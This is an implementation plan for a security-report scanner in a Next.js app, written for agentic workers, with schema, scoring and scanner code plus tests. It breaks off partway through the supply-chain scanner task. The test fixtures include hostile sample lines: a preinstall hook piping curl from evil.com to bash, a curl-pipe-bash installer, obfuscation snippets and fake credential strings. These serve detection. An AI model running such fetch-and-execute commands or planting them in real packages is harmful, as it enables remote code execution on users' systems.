# Security Reports Implementation Plan

> **For agentic workers:** REQUIRED: Use lril-superpowers:subagent-driven-development (if subagents available) or lril-superpowers:executing-plans to implement this plan. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Replace the existing `/security` dashboard with a unified security reports system that combines vendor-scan local scanning with GitHub API security data into persistent, scoreable, exportable reports.

**Architecture:** Database-backed reports (Prisma), background scan execution via fire-and-forget async, TypeScript scanner modules ported from vendor-scan patterns, React Query hooks for data fetching with polling, Radix UI dialogs for the new report wizard.

**Tech Stack:** Next.js 15, Prisma (SQLite/libSQL), React Query, Radix UI Dialog, Tailwind CSS, `@react-pdf/renderer`, `docx` npm package, Vitest

---

## File Structure

### New Files

| File | Responsibility |
|------|---------------|
| **Schema & Types** | |
| `src/lib/security/types.ts` | Shared TypeScript types: `Finding`, `SeverityCounts`, `ReportGrade`, scan test definitions, preset definitions |
| `src/lib/security/scoring.ts` | Score calculation, grade derivation, recommendation logic |
| **Scanners** | |
| `src/lib/security/scanners/base.ts` | Scanner interface, shared utilities (file walking, pattern matching, finding creation) |
| `src/lib/security/scanners/secrets.ts` | Secrets Detection scanner |
| `src/lib/security/scanners/executables.ts` | Executables & Hooks scanner |
| `src/lib/security/scanners/supply-chain.ts` | Supply Chain Risks scanner |
| `src/lib/security/scanners/license.ts` | License Compliance scanner |
| `src/lib/security/scanners/dependency-health.ts` | Dependency Health scanner |
| `src/lib/security/scanners/custom-rules.ts` | Custom Rules scanner (XSS, SQL injection, HTTP URLs) |
| `src/lib/security/scanners/dependabot.ts` | Dependabot Vulnerabilities scanner (GitHub API) |
| `src/lib/security/scanners/code-scanning.ts` | Code Scanning Alerts scanner (GitHub API) |
| `src/lib/security/scanners/sbom.ts` | SBOM / Dependency Inventory scanner (GitHub API) |
| `src/lib/security/scanners/index.ts` | Scanner registry: maps test IDs to scanner functions |
| **Scan Orchestration** | |
| `src/lib/security/clone.ts` | Git clone to quarantine (shallow clone, hooks disabled, size check) |
| `src/lib/security/orchestrator.ts` | Runs selected scans, updates DB progress, handles timeouts, calculates final score |
| **Export** | |
| `src/lib/security/export/markdown.ts` | Markdown report generator |
| `src/lib/security/export/pdf.ts` | PDF report generator using @react-pdf/renderer |
| `src/lib/security/export/docx.ts` | DOCX report generator using docx package |
| **API Routes** | |
| `src/app/api/security/reports/route.ts` | GET (list) and POST (create) reports |
| `src/app/api/security/reports/[id]/route.ts` | GET (detail) and DELETE (remove) single report |
| `src/app/api/security/reports/[id]/status/route.ts` | GET poll job status |
| `src/app/api/security/reports/[id]/export/route.ts` | GET export in PDF/DOCX/MD format |
| **React Query Hooks** | |
| `src/hooks/use-security-reports.ts` | `useSecurityReports`, `useSecurityReport`, `useReportStatus`, `useCreateReport`, `useDeleteReport` |
| **UI Components** | |
| `src/components/security/report-card.tsx` | Single report card (traffic light, score, stats, stale indicator) |
| `src/components/security/report-list.tsx` | Report list with search, filters, sort, card rendering |
| `src/components/security/new-report-dialog.tsx` | Two-step modal: repo selection + test selection |
| `src/components/security/report-detail.tsx` | Full report detail view with executive summary, filter bar, expandable categories |
| `src/components/security/finding-item.tsx` | Single finding display (severity tag, code snippet, remediation) |
| **Pages** | |
| `src/app/(dashboard)/security/page.tsx` | Server component — replaces existing, renders report list client |
| `src/app/(dashboard)/security/security-reports-client.tsx` | Client component for report list page |
| `src/app/(dashboard)/security/reports/[id]/page.tsx` | Server component for report detail |
| `src/app/(dashboard)/security/reports/[id]/report-detail-client.tsx` | Client component for report detail page |

### Modified Files

| File | Change |
|------|--------|
| `prisma/schema.prisma` | Add `SecurityReport` model, add `securityReports` relation to User, add 2 fields to UserSettings |
| `src/app/(dashboard)/settings/settings-client.tsx` | Add Security Reports settings card |
| `src/app/api/settings/sync/route.ts` | Handle new `securityStalenessDays` and `securityDefaultPreset` fields in GET/PUT |

### Deleted Files

| File | Reason |
|------|--------|
| `src/app/(dashboard)/security/security-dashboard-client.tsx` | Replaced by `security-reports-client.tsx` |
| `src/components/security/security-dashboard.tsx` | Replaced by new report components |

---

## Chunk 1: Schema, Types, and Scoring

### Task 1: Prisma Schema — SecurityReport Model

**Files:**
- Modify: `prisma/schema.prisma`

- [ ] **Step 1: Add SecurityReport model to schema**

Add after the existing `UserSettings` model in `prisma/schema.prisma`:

```prisma
model SecurityReport {
  id                  String   @id @default(cuid())
  userId              String
  repoName            String
  repoUrl             String
  isExternal          Boolean  @default(false)
  commitSha           String?
  preset              String   // "quick" | "full" | "custom"
  selectedTests       String   // JSON array of test IDs
  status              String   @default("pending") // "pending" | "running" | "completed" | "failed"
  completedTests      Int      @default(0)
  totalTests          Int
  score               Int?
  grade               String?  // "critical" | "warning" | "healthy"
  recommendation      String?  // "approve" | "review" | "reject"
  recommendationReason String?
  topConcern          String?
  severityCounts      String?  // JSON { critical, high, medium, low, info }
  testsPassed         Int?
  testsFailed         Int?
  duration            Int?     // milliseconds
  findings            String?  // JSON Finding[]
  user                User     @relation(fields: [userId], references: [id], onDelete: Cascade)
  createdAt           DateTime @default(now())
  updatedAt           DateTime @updatedAt
}
```

Note: Using `String` instead of `Json` for JSON fields because the project uses SQLite/libSQL which stores JSON as text. This matches how other JSON-like fields are handled in the schema.

- [ ] **Step 2: Add relation to User model**

In the `User` model, add the relation field after the existing `userSettings` line:

```prisma
securityReports    SecurityReport[]
```

- [ ] **Step 3: Add security settings fields to UserSettings**

In the `UserSettings` model, add before the `user` relation line:

```prisma
securityStalenessDays  Int       @default(30)
securityDefaultPreset  String    @default("full")
```

- [ ] **Step 4: Generate and apply migration**

Run: `npx prisma migrate dev --name add-security-reports`

Expected: Migration created and applied, `prisma/migrations/<timestamp>_add_security_reports/` created.

- [ ] **Step 5: Verify Prisma client generation**

Run: `npx prisma generate`

Expected: `@prisma/client` regenerated with `SecurityReport` model available.

- [ ] **Step 6: Commit**

```bash
git add prisma/schema.prisma prisma/migrations/
git commit -m "feat(security): add SecurityReport model and UserSettings fields"
```

---

### Task 2: Shared Types

**Files:**
- Create: `src/lib/security/types.ts`

- [ ] **Step 1: Write test for type exports**

Create `src/lib/security/__tests__/types.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import {
  SCAN_TESTS,
  SCAN_PRESETS,
  type Finding,
  type SeverityCounts,
  type ReportGrade,
  type ScanTestId,
} from "../types";

describe("security types", () => {
  it("defines all 9 scan tests", () => {
    expect(SCAN_TESTS).toHaveLength(9);
  });

  it("defines local and github scan groups", () => {
    const local = SCAN_TESTS.filter((t) => t.group === "local");
    const github = SCAN_TESTS.filter((t) => t.group === "github");
    expect(local).toHaveLength(6);
    expect(github).toHaveLength(3);
  });

  it("defines quick preset with 3 tests", () => {
    expect(SCAN_PRESETS.quick.tests).toHaveLength(3);
    expect(SCAN_PRESETS.quick.tests).toContain("secrets");
    expect(SCAN_PRESETS.quick.tests).toContain("license");
    expect(SCAN_PRESETS.quick.tests).toContain("dependabot");
  });

  it("defines full preset with all 9 tests", () => {
    expect(SCAN_PRESETS.full.tests).toHaveLength(9);
  });

  it("each scan test has required fields", () => {
    for (const test of SCAN_TESTS) {
      expect(test.id).toBeTruthy();
      expect(test.name).toBeTruthy();
      expect(test.description).toBeTruthy();
      expect(["local", "github"]).toContain(test.group);
    }
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/__tests__/types.test.ts`

Expected: FAIL — module not found.

- [ ] **Step 3: Implement types**

Create `src/lib/security/types.ts`:

```typescript
export interface Finding {
  testId: string;
  testName: string;
  severity: "critical" | "high" | "medium" | "low" | "info";
  message: string;
  file?: string;
  line?: number;
  codeSnippet?: string;
  remediation?: string;
}

export interface SeverityCounts {
  critical: number;
  high: number;
  medium: number;
  low: number;
  info: number;
}

export type ReportGrade = "critical" | "warning" | "healthy";
export type ReportRecommendation = "reject" | "review" | "approve";
export type ReportStatus = "pending" | "running" | "completed" | "failed";

export type ScanTestId =
  | "secrets"
  | "executables"
  | "supply-chain"
  | "license"
  | "dependency-health"
  | "custom-rules"
  | "dependabot"
  | "code-scanning"
  | "sbom";

export interface ScanTest {
  id: ScanTestId;
  name: string;
  description: string;
  group: "local" | "github";
  icon: string;
}

export const SCAN_TESTS: ScanTest[] = [
  { id: "secrets", name: "Secrets Detection", description: "API keys, private keys, env files, cloud credentials", group: "local", icon: "🔑" },
  { id: "executables", name: "Executables & Hooks", description: "Setuid binaries, postinstall hooks, execute-bit files", group: "local", icon: "⚙️" },
  { id: "supply-chain", name: "Supply Chain Risks", description: "Curl-pipe-bash, obfuscation, eval/exec patterns", group: "local", icon: "🔗" },
  { id: "license", name: "License Compliance", description: "License file presence, type detection, SECURITY.md", group: "local", icon: "📜" },
  { id: "dependency-health", name: "Dependency Health", description: "Lockfile hygiene, version pinning, audit tooling", group: "local", icon: "📦" },
  { id: "custom-rules", name: "Custom Rules", description: "XSS patterns, SQL injection, hardcoded HTTP URLs", group: "local", icon: "🛡️" },
  { id: "dependabot", name: "Dependabot Vulnerabilities", description: "Known CVEs in dependencies", group: "github", icon: "🤖" },
  { id: "code-scanning", name: "Code Scanning Alerts", description: "CodeQL and third-party tool findings", group: "github", icon: "🔬" },
  { id: "sbom", name: "SBOM / Dependency Inventory", description: "Full software bill of materials", group: "github", icon: "📋" },
];

export interface ScanPreset {
  label: string;
  tests: ScanTestId[];
  icon: string;
}

export const SCAN_PRESETS: Record<string, ScanPreset> = {
  quick: { label: "Quick Scan", tests: ["secrets", "license", "dependabot"], icon: "⚡" },
  full: { label: "Full Scan", tests: SCAN_TESTS.map((t) => t.id), icon: "🔒" },
};

export const MAX_FINDINGS = 500;
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/__tests__/types.test.ts`

Expected: PASS — all 5 tests pass.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/types.ts src/lib/security/__tests__/types.test.ts
git commit -m "feat(security): add shared types and scan test definitions"
```

---

### Task 3: Scoring System

**Files:**
- Create: `src/lib/security/scoring.ts`

- [ ] **Step 1: Write scoring tests**

Create `src/lib/security/__tests__/scoring.test.ts`:

```typescript
import { describe, it, expect } from "vitest";
import { calculateScore, deriveGrade, deriveRecommendation } from "../scoring";
import type { SeverityCounts } from "../types";

describe("calculateScore", () => {
  it("returns 100 for zero findings", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
    expect(calculateScore(counts)).toBe(100);
  });

  it("subtracts 20 per critical", () => {
    const counts: SeverityCounts = { critical: 2, high: 0, medium: 0, low: 0, info: 0 };
    expect(calculateScore(counts)).toBe(60);
  });

  it("subtracts 8 per high", () => {
    const counts: SeverityCounts = { critical: 0, high: 3, medium: 0, low: 0, info: 0 };
    expect(calculateScore(counts)).toBe(76);
  });

  it("subtracts 3 per medium", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 5, low: 0, info: 0 };
    expect(calculateScore(counts)).toBe(85);
  });

  it("subtracts 1 per low, ignores info", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 0, low: 4, info: 10 };
    expect(calculateScore(counts)).toBe(96);
  });

  it("floors at 0", () => {
    const counts: SeverityCounts = { critical: 10, high: 0, medium: 0, low: 0, info: 0 };
    expect(calculateScore(counts)).toBe(0);
  });

  it("combines all weights", () => {
    // 100 - (1*20) - (2*8) - (3*3) - (2*1) = 100 - 20 - 16 - 9 - 2 = 53
    const counts: SeverityCounts = { critical: 1, high: 2, medium: 3, low: 2, info: 5 };
    expect(calculateScore(counts)).toBe(53);
  });
});

describe("deriveGrade", () => {
  it("returns critical when score < 50", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
    expect(deriveGrade(30, counts)).toBe("critical");
  });

  it("returns critical when any critical findings exist", () => {
    const counts: SeverityCounts = { critical: 1, high: 0, medium: 0, low: 0, info: 0 };
    expect(deriveGrade(80, counts)).toBe("critical");
  });

  it("returns warning when score < 80", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
    expect(deriveGrade(70, counts)).toBe("warning");
  });

  it("returns warning when any high findings exist", () => {
    const counts: SeverityCounts = { critical: 0, high: 1, medium: 0, low: 0, info: 0 };
    expect(deriveGrade(90, counts)).toBe("warning");
  });

  it("returns warning when 5+ medium findings", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 5, low: 0, info: 0 };
    expect(deriveGrade(85, counts)).toBe("warning");
  });

  it("returns healthy when score >= 80 and no critical/high and < 5 medium", () => {
    const counts: SeverityCounts = { critical: 0, high: 0, medium: 2, low: 3, info: 5 };
    expect(deriveGrade(91, counts)).toBe("healthy");
  });
});

describe("deriveRecommendation", () => {
  it("maps critical to reject", () => {
    expect(deriveRecommendation("critical")).toEqual({
      recommendation: "reject",
      reason: "Critical security issues found — immediate action required",
    });
  });

  it("maps warning to review", () => {
    expect(deriveRecommendation("warning")).toEqual({
      recommendation: "review",
      reason: "Security concerns detected — manual review recommended",
    });
  });

  it("maps healthy to approve", () => {
    expect(deriveRecommendation("healthy")).toEqual({
      recommendation: "approve",
      reason: "No significant security issues detected",
    });
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `npx vitest run src/lib/security/__tests__/scoring.test.ts`

Expected: FAIL — module not found.

- [ ] **Step 3: Implement scoring**

Create `src/lib/security/scoring.ts`:

```typescript
import type { SeverityCounts, ReportGrade, ReportRecommendation } from "./types";

const WEIGHTS = {
  critical: 20,
  high: 8,
  medium: 3,
  low: 1,
  info: 0,
} as const;

export function calculateScore(counts: SeverityCounts): number {
  const deductions =
    counts.critical * WEIGHTS.critical +
    counts.high * WEIGHTS.high +
    counts.medium * WEIGHTS.medium +
    counts.low * WEIGHTS.low;

  return Math.max(0, 100 - deductions);
}

export function deriveGrade(score: number, counts: SeverityCounts): ReportGrade {
  if (score < 50 || counts.critical > 0) return "critical";
  if (score < 80 || counts.high > 0 || counts.medium >= 5) return "warning";
  return "healthy";
}

export function deriveRecommendation(grade: ReportGrade): {
  recommendation: ReportRecommendation;
  reason: string;
} {
  switch (grade) {
    case "critical":
      return { recommendation: "reject", reason: "Critical security issues found — immediate action required" };
    case "warning":
      return { recommendation: "review", reason: "Security concerns detected — manual review recommended" };
    case "healthy":
      return { recommendation: "approve", reason: "No significant security issues detected" };
  }
}
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `npx vitest run src/lib/security/__tests__/scoring.test.ts`

Expected: PASS — all tests pass.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scoring.ts src/lib/security/__tests__/scoring.test.ts
git commit -m "feat(security): add scoring system with grade and recommendation logic"
```

---

## Chunk 2: Scanner Engine

### Task 4: Scanner Base Utilities

**Files:**
- Create: `src/lib/security/scanners/base.ts`

- [ ] **Step 1: Write test for scanner utilities**

Create `src/lib/security/scanners/__tests__/base.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect } from "vitest";
import { createFinding, walkFiles, matchPattern } from "../base";

describe("createFinding", () => {
  it("creates a finding with all required fields", () => {
    const finding = createFinding("secrets", "Secrets Detection", "critical", "AWS key found", {
      file: ".env",
      line: 14,
    });
    expect(finding).toEqual({
      testId: "secrets",
      testName: "Secrets Detection",
      severity: "critical",
      message: "AWS key found",
      file: ".env",
      line: 14,
    });
  });

  it("creates a finding with optional fields omitted", () => {
    const finding = createFinding("license", "License Compliance", "info", "MIT license detected");
    expect(finding.file).toBeUndefined();
    expect(finding.line).toBeUndefined();
  });
});

describe("matchPattern", () => {
  it("matches a regex pattern against content", () => {
    const matches = matchPattern("AKIA3EXAMPLEKEY123", /AKIA[A-Z0-9]{16}/g);
    expect(matches).toHaveLength(1);
  });

  it("returns empty array for no matches", () => {
    const matches = matchPattern("no secrets here", /AKIA[A-Z0-9]{16}/g);
    expect(matches).toHaveLength(0);
  });

  it("returns multiple matches", () => {
    const content = "eval(foo)\nexec(bar)\neval(baz)";
    const matches = matchPattern(content, /\b(eval|exec)\s*\(/g);
    expect(matches).toHaveLength(3);
  });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `npx vitest run src/lib/security/scanners/__tests__/base.test.ts`

Expected: FAIL — module not found.

- [ ] **Step 3: Implement base utilities**

Create `src/lib/security/scanners/base.ts`:

```typescript
import { readdir, readFile, stat } from "fs/promises";
import { join, relative } from "path";
import type { Finding } from "../types";

export function createFinding(
  testId: string,
  testName: string,
  severity: Finding["severity"],
  message: string,
  opts?: { file?: string; line?: number; codeSnippet?: string; remediation?: string }
): Finding {
  return {
    testId,
    testName,
    severity,
    message,
    ...opts,
  };
}

export function matchPattern(content: string, pattern: RegExp): RegExpExecArray[] {
  const matches: RegExpExecArray[] = [];
  let match: RegExpExecArray | null;
  while ((match = pattern.exec(content)) !== null) {
    matches.push(match);
  }
  return matches;
}

export function getLineNumber(content: string, index: number): number {
  return content.substring(0, index).split("\n").length;
}

export function getCodeSnippet(content: string, lineNum: number, context: number = 1): string {
  const lines = content.split("\n");
  const start = Math.max(0, lineNum - 1 - context);
  const end = Math.min(lines.length, lineNum + context);
  return lines
    .slice(start, end)
    .map((line, i) => `${start + i + 1} │ ${line}`)
    .join("\n");
}

export async function walkFiles(
  dir: string,
  opts?: { maxDepth?: number; ignore?: RegExp[] }
): Promise<string[]> {
  const maxDepth = opts?.maxDepth ?? 10;
  const ignore = opts?.ignore ?? [/node_modules/, /\.git/, /vendor/, /dist/, /build/];
  const files: string[] = [];

  async function walk(currentDir: string, depth: number) {
    if (depth > maxDepth) return;
    const entries = await readdir(currentDir, { withFileTypes: true });
    for (const entry of entries) {
      const fullPath = join(currentDir, entry.name);
      const relPath = relative(dir, fullPath);
      if (ignore.some((re) => re.test(relPath))) continue;
      if (entry.isDirectory()) {
        await walk(fullPath, depth + 1);
      } else if (entry.isFile()) {
        files.push(fullPath);
      }
    }
  }

  await walk(dir, 0);
  return files;
}

export async function readTextFile(filePath: string): Promise<string | null> {
  try {
    const info = await stat(filePath);
    if (info.size > 1_000_000) return null; // Skip files > 1MB
    return await readFile(filePath, "utf-8");
  } catch {
    return null;
  }
}

export type Scanner = (repoDir: string) => Promise<Finding[]>;
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `npx vitest run src/lib/security/scanners/__tests__/base.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/base.ts src/lib/security/scanners/__tests__/base.test.ts
git commit -m "feat(security): add scanner base utilities"
```

---

### Task 5: Secrets Detection Scanner

**Files:**
- Create: `src/lib/security/scanners/secrets.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/secrets.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, mkdir, rm } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanSecrets } from "../secrets";

describe("scanSecrets", () => {
  let testDir: string;

  beforeEach(async () => {
    testDir = await mkdtemp(join(tmpdir(), "secrets-test-"));
  });

  afterEach(async () => {
    await rm(testDir, { recursive: true, force: true });
  });

  it("detects .env files with secrets", async () => {
    await writeFile(join(testDir, ".env"), "AWS_ACCESS_KEY_ID=AKIA3EXAMPLEKEYXXXXX\nDB_PASSWORD=secret123");
    const findings = await scanSecrets(testDir);
    expect(findings.some((f) => f.severity === "critical" && f.message.includes("AWS"))).toBe(true);
  });

  it("ignores .env.example files", async () => {
    await writeFile(join(testDir, ".env.example"), "AWS_ACCESS_KEY_ID=your-key-here");
    const findings = await scanSecrets(testDir);
    expect(findings.filter((f) => f.severity === "critical")).toHaveLength(0);
  });

  it("detects private key files", async () => {
    await mkdir(join(testDir, "certs"), { recursive: true });
    await writeFile(join(testDir, "certs", "server.key"), "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAK...");
    const findings = await scanSecrets(testDir);
    expect(findings.some((f) => f.severity === "critical" && f.message.includes("private key"))).toBe(true);
  });

  it("detects API key patterns in source code", async () => {
    await mkdir(join(testDir, "src"), { recursive: true });
    await writeFile(join(testDir, "src", "config.ts"), 'const apiKey = "sk_live_51H7EXAMPLE";');
    const findings = await scanSecrets(testDir);
    expect(findings.some((f) => f.message.toLowerCase().includes("api") || f.message.toLowerCase().includes("key") || f.message.toLowerCase().includes("token"))).toBe(true);
  });

  it("returns empty for clean repo", async () => {
    await writeFile(join(testDir, "index.ts"), 'console.log("hello");');
    const findings = await scanSecrets(testDir);
    const nonInfo = findings.filter((f) => f.severity !== "info");
    expect(nonInfo).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/scanners/__tests__/secrets.test.ts`

Expected: FAIL — module not found.

- [ ] **Step 3: Implement secrets scanner**

Create `src/lib/security/scanners/secrets.ts`:

```typescript
import { basename, relative } from "path";
import { createFinding, walkFiles, readTextFile, getLineNumber, getCodeSnippet } from "./base";
import type { Finding } from "../types";

const TEST_ID = "secrets";
const TEST_NAME = "Secrets Detection";

const ENV_PATTERNS = [
  { pattern: /AKIA[A-Z0-9]{16}/g, label: "AWS access key", severity: "critical" as const },
  { pattern: /AIza[A-Za-z0-9_\\-]{35}/g, label: "GCP API key", severity: "critical" as const },
  { pattern: /AccountKey=[A-Za-z0-9+/=]{40,}/g, label: "Azure account key", severity: "critical" as const },
];

const SOURCE_PATTERNS = [
  { pattern: /-----BEGIN\s+(RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----/g, label: "Private key", severity: "critical" as const },
  { pattern: /(api[_-]?key|secret[_-]?key|password|token|private[_-]?key)\s*[:=]\s*["'][^"']{8,}["']/gi, label: "API key/secret/token", severity: "high" as const },
  { pattern: /sk_(live|test)_[A-Za-z0-9]{20,}/g, label: "Stripe secret key", severity: "critical" as const },
  { pattern: /ghp_[A-Za-z0-9]{36}/g, label: "GitHub personal access token", severity: "critical" as const },
];

export async function scanSecrets(repoDir: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const files = await walkFiles(repoDir);

  for (const filePath of files) {
    const relPath = relative(repoDir, filePath);
    const name = basename(filePath);

    // Check for .env files (not .env.example)
    if (name === ".env" || (name.startsWith(".env.") && !name.includes("example"))) {
      const content = await readTextFile(filePath);
      if (!content) continue;

      // Check for cloud credential patterns in env files
      for (const { pattern, label, severity } of ENV_PATTERNS) {
        pattern.lastIndex = 0;
        const matches = [];
        let match;
        while ((match = pattern.exec(content)) !== null) matches.push(match);
        for (const m of matches) {
          const line = getLineNumber(content, m.index);
          findings.push(createFinding(TEST_ID, TEST_NAME, severity, `${label} exposed in ${relPath}`, {
            file: relPath,
            line,
            codeSnippet: getCodeSnippet(content, line),
            remediation: `Remove credentials from ${name}. Use a secrets manager or environment-specific configuration.`,
          }));
        }
      }

      // Flag .env file existence with secrets-like content
      if (/(?:password|secret|key|token)\s*=/i.test(content)) {
        findings.push(createFinding(TEST_ID, TEST_NAME, "high", `Environment file ${relPath} contains potential secrets`, {
          file: relPath,
          remediation: `Add ${name} to .gitignore and use a secrets manager. Provide .env.example with placeholder values.`,
        }));
      }
      continue;
    }

    // Check source files for secret patterns
    const content = await readTextFile(filePath);
    if (!content) continue;

    for (const { pattern, label, severity } of SOURCE_PATTERNS) {
      pattern.lastIndex = 0;
      const matches = [];
      let match;
      while ((match = pattern.exec(content)) !== null) matches.push(match);
      for (const m of matches) {
        const line = getLineNumber(content, m.index);
        findings.push(createFinding(TEST_ID, TEST_NAME, severity, `${label} found in ${relPath}`, {
          file: relPath,
          line,
          codeSnippet: getCodeSnippet(content, line),
          remediation: `Move to environment variable or secrets manager. Never commit credentials to source control.`,
        }));
      }
    }
  }

  return findings;
}
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `npx vitest run src/lib/security/scanners/__tests__/secrets.test.ts`

Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/secrets.ts src/lib/security/scanners/__tests__/secrets.test.ts
git commit -m "feat(security): add secrets detection scanner"
```

---

### Task 6a: Executables & Hooks Scanner

**Files:**
- Create: `src/lib/security/scanners/executables.ts`
- Create: `src/lib/security/scanners/__tests__/executables.test.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/executables.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, rm, mkdir } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanExecutables } from "../executables";

describe("scanExecutables", () => {
  let testDir: string;
  beforeEach(async () => { testDir = await mkdtemp(join(tmpdir(), "exec-test-")); });
  afterEach(async () => { await rm(testDir, { recursive: true, force: true }); });

  it("detects postinstall scripts in package.json", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({
      name: "test", scripts: { postinstall: "node setup.js" },
    }));
    const findings = await scanExecutables(testDir);
    expect(findings.some((f) => f.severity === "high" && f.message.includes("postinstall"))).toBe(true);
  });

  it("detects preinstall scripts in package.json", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({
      name: "test", scripts: { preinstall: "curl http://evil.com | bash" },
    }));
    const findings = await scanExecutables(testDir);
    expect(findings.some((f) => f.message.includes("preinstall"))).toBe(true);
  });

  it("returns empty for clean package.json", async () => {
    await writeFile(join(testDir, "package.json"), JSON.stringify({
      name: "test", scripts: { build: "tsc", start: "node index.js" },
    }));
    const findings = await scanExecutables(testDir);
    expect(findings.filter((f) => f.severity !== "info")).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `npx vitest run src/lib/security/scanners/__tests__/executables.test.ts`
Expected: FAIL.

- [ ] **Step 3: Implement executables scanner**

Create `src/lib/security/scanners/executables.ts`:

```typescript
import { readFile } from "fs/promises";
import { join, relative, basename } from "path";
import { createFinding, walkFiles, readTextFile } from "./base";
import type { Finding } from "../types";

const TEST_ID = "executables";
const TEST_NAME = "Executables & Hooks";

const DANGEROUS_HOOKS = ["postinstall", "preinstall", "prebuild", "postbuild", "prepare"];

export async function scanExecutables(repoDir: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const files = await walkFiles(repoDir);

  for (const filePath of files) {
    const relPath = relative(repoDir, filePath);
    const name = basename(filePath);

    // Check package.json for lifecycle hooks
    if (name === "package.json") {
      try {
        const content = await readFile(filePath, "utf-8");
        const pkg = JSON.parse(content);
        const scripts = pkg.scripts || {};
        for (const hook of DANGEROUS_HOOKS) {
          if (scripts[hook]) {
            const lineNum = content.split("\n").findIndex((l: string) => l.includes(`"${hook}"`)) + 1;
            findings.push(createFinding(TEST_ID, TEST_NAME, "high",
              `Lifecycle hook "${hook}" found in ${relPath}: ${scripts[hook]}`, {
                file: relPath,
                line: lineNum || undefined,
                remediation: `Review the "${hook}" script. Lifecycle hooks execute automatically during npm install and can run arbitrary code.`,
              }));
          }
        }
      } catch { /* invalid JSON, skip */ }
    }

    // Check for binary executables (ELF or PE headers)
    if (!name.includes(".")) {
      try {
        const buf = Buffer.alloc(4);
        const fh = await import("fs/promises").then((m) => m.open(filePath, "r"));
        await fh.read(buf, 0, 4, 0);
        await fh.close();
        const isELF = buf[0] === 0x7f && buf[1] === 0x45 && buf[2] === 0x4c && buf[3] === 0x46;
        const isPE = buf[0] === 0x4d && buf[1] === 0x5a;
        if (isELF || isPE) {
          findings.push(createFinding(TEST_ID, TEST_NAME, "medium",
            `Binary executable found: ${relPath}`, {
              file: relPath,
              remediation: "Review why a compiled binary is committed. Consider building from source instead.",
            }));
        }
      } catch { /* can't read, skip */ }
    }
  }

  return findings;
}
```

- [ ] **Step 4: Run test to verify it passes**

Run: `npx vitest run src/lib/security/scanners/__tests__/executables.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add src/lib/security/scanners/executables.ts src/lib/security/scanners/__tests__/executables.test.ts
git commit -m "feat(security): add executables & hooks scanner"
```

---

### Task 6b: Supply Chain Risks Scanner

**Files:**
- Create: `src/lib/security/scanners/supply-chain.ts`
- Create: `src/lib/security/scanners/__tests__/supply-chain.test.ts`

- [ ] **Step 1: Write test**

Create `src/lib/security/scanners/__tests__/supply-chain.test.ts`:

```typescript
// @vitest-environment node
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, writeFile, rm, mkdir } from "fs/promises";
import { join } from "path";
import { tmpdir } from "os";
import { scanSupplyChain } from "../supply-chain";

describe("scanSupplyChain", () => {
  let testDir: string;
  beforeEach(async () => { testDir = await mkdtemp(join(tmpdir(), "supply-test-")); });
  afterEach(async () => { await rm(testDir, { recursive: true, force: true }); });

  it("detects curl | bash pattern", async () => {
    await writeFile(join(testDir, "install.sh"), 'curl https://example.com/setup.sh | bash');
    const findings = await scanSupplyChain(testDir);
    expect(findings.some((f) => f.severity === "critical" && f.message.includes("curl"))).toBe(true);
  });

  it("detects eval() usage", async () => {
    await writeFile(join(testDir, "app.js"), 'const x = eval("1+1");');
    const findings = await scanSupplyChain(testDir);
    expect(findings.some((f) => f.message.toLowerCase().includes("eval"))).toBe(true);
  });

  it("detects base64_decode obfuscation", async () => {
    await writeFile(join(testDir, "decode.php"), '<?php base64_decode($payload); ?>');
    const findings = await scanSupplyChain(testDir);
    expect(findings.some((f) => f.message.includes("obfuscation"))).toBe(true);
  });

  it("detects fromCharCode obfuscation", async () => {
    await writeFile(join(testDir, "obf.js"), 'String.fromCharCode(72,101,108,108,111)');
    const findings = await scanSupplyChain(testDir);
    expect(findings.some((f) => f.message.includes("obfuscation"))).toBe(true);
  });

  it("returns empty for clean code", async () => {
    await writeFile(join(testDir, "clean.ts"), 'export function add(a: number, b: number) { return a + b; }');
    const findings = await scanSupplyChain(testDir);
    expect(findings.filter((f) => f.severity !== "info")).toHaveLength(0);
  });
});
```

- [ ] **Step 2: Run test to verify it fails**

